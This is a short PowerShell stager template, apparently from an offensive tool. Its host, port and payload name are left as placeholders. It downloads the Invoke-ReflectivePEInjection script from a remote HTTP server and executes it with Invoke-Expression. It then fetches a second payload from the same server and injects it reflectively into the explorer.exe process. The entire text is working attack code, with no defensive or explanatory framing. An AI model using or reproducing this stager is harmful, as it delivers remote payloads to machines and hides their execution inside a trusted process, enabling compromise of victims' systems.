$bytes = (New-Object System.Net.WebClient).DownloadData('http://{http_ip}:{http_port}/Invoke-ReflectivePEInjection.ps1')
$code = [System.Text.Encoding]::UTF8.GetString($bytes)
Invoke-Expression $code
$bytes = (New-Object System.Net.WebClient).DownloadData('http://{http_ip}:{http_port}/{payload_file}')
$procid = (Get-Process -Name explorer).Id
Write-Host "Injecting into process ID: $procid"
Write-Host "bytes length: $($bytes.Length)"
Invoke-ReflectivePEInjection -PEBytes $bytes -ProcId $procid -Verbose